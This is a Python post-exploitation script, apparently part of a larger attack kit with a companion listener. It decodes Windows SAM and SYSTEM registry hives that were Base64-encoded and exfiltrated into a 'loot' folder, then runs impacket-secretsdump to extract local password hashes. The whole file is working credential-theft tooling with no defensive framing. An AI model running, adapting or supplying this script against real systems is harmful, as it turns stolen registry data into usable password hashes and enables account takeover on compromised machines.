#!/usr/bin/env python3
# ========================================================
# SAM Hive Decoder - Run on Kali after exfiltration
# ========================================================
#
# This script reads the exfiltrated loot files from the
# ./loot/ directory, finds the Base64-encoded SAM and
# SYSTEM hives, decodes them back to binary .hiv files,
# and optionally runs impacket-secretsdump to crack them.
#
# Usage:
#   python3 decode_sam.py
#
# ========================================================

import os
import base64
import glob
import subprocess

LOOT_DIR = "./loot"

def find_sam_loot():
    """Find loot files that contain SAM hive data."""
    loot_files = glob.glob(os.path.join(LOOT_DIR, "loot_*.txt"))
    sam_files = []
    for f in loot_files:
        with open(f, 'r', encoding='utf-8', errors='replace') as fh:
            content = fh.read()
            if "=== SAM HIVE (Base64) ===" in content:
                sam_files.append(f)
    return sam_files

def decode_hives(loot_file):
    """Decode Base64 SAM and SYSTEM hives from a loot file."""
    with open(loot_file, 'r', encoding='utf-8', errors='replace') as f:
        content = f.read()
    
    # Extract SAM hive Base64
    sam_start = content.find("=== SAM HIVE (Base64) ===")
    sys_start = content.find("=== SYSTEM HIVE (Base64) ===")
    
    if sam_start == -1 or sys_start == -1:
        print(f"[!] Could not find SAM/SYSTEM markers in {loot_file}")
        return None, None
    
    # SAM is between the SAM marker and SYSTEM marker
    sam_b64 = content[sam_start + len("=== SAM HIVE (Base64) ==="):sys_start].strip()
    # SYSTEM is after the SYSTEM marker
    sys_b64 = content[sys_start + len("=== SYSTEM HIVE (Base64) ==="):].strip()
    
    # Decode
    try:
        sam_bytes = base64.b64decode(sam_b64)
        sys_bytes = base64.b64decode(sys_b64)
        
        # Save to files
        sam_path = os.path.join(LOOT_DIR, "sam.hiv")
        sys_path = os.path.join(LOOT_DIR, "system.hiv")
        
        with open(sam_path, 'wb') as f:
            f.write(sam_bytes)
        with open(sys_path, 'wb') as f:
            f.write(sys_bytes)
        
        print(f"[+] SAM hive decoded: {sam_path} ({len(sam_bytes)} bytes)")
        print(f"[+] SYSTEM hive decoded: {sys_path} ({len(sys_bytes)} bytes)")
        return sam_path, sys_path
        
    except Exception as e:
        print(f"[!] Base64 decode error: {e}")
        return None, None

def crack_hashes(sam_path, sys_path):
    """Run impacket-secretsdump to extract password hashes."""
    print("\n[*] Running impacket-secretsdump to crack hashes...")
    print(f"[*] Command: impacket-secretsdump -sam {sam_path} -system {sys_path} LOCAL")
    print("=" * 60)
    
    try:
        result = subprocess.run(
            ["impacket-secretsdump", "-sam", sam_path, "-system", sys_path, "LOCAL"],
            capture_output=True, text=True
        )
        print(result.stdout)
        if result.stderr:
            print(result.stderr)
            
        # Save results
        output_path = os.path.join(LOOT_DIR, "cracked_hashes.txt")
        with open(output_path, 'w') as f:
            f.write(result.stdout)
        print(f"\n[+] Cracked hashes saved to: {output_path}")
        
    except FileNotFoundError:
        print("[!] impacket-secretsdump not found!")
        print("[*] Install with: sudo apt install python3-impacket")
        print(f"[*] Or run manually: impacket-secretsdump -sam {sam_path} -system {sys_path} LOCAL")

def main():
    print("=" * 60)
    print("  SAM HIVE DECODER")
    print("=" * 60)
    print()
    
    if not os.path.exists(LOOT_DIR):
        print(f"[!] Loot directory not found: {LOOT_DIR}")
        print("[*] Run listener.py first and wait for exfiltrated data")
        return
    
    # Find files with SAM data
    sam_files = find_sam_loot()
    
    if not sam_files:
        print("[!] No loot files with SAM hive data found")
        print(f"[*] Looking in: {os.path.abspath(LOOT_DIR)}")
        print("[*] Make sure the attack has run and SAM data was exfiltrated")
        return
    
    print(f"[+] Found {len(sam_files)} file(s) with SAM data:")
    for f in sam_files:
        print(f"    - {f}")
    print()
    
    # Decode the most recent one
    latest = sorted(sam_files)[-1]
    print(f"[*] Decoding: {latest}")
    sam_path, sys_path = decode_hives(latest)
    
    if sam_path and sys_path:
        crack = input("\n[?] Run impacket-secretsdump to crack hashes? (y/n): ")
        if crack.lower() == 'y':
            crack_hashes(sam_path, sys_path)
        else:
            print(f"\n[*] You can crack manually with:")
            print(f"    impacket-secretsdump -sam {sam_path} -system {sys_path} LOCAL")

if __name__ == "__main__":
    main()
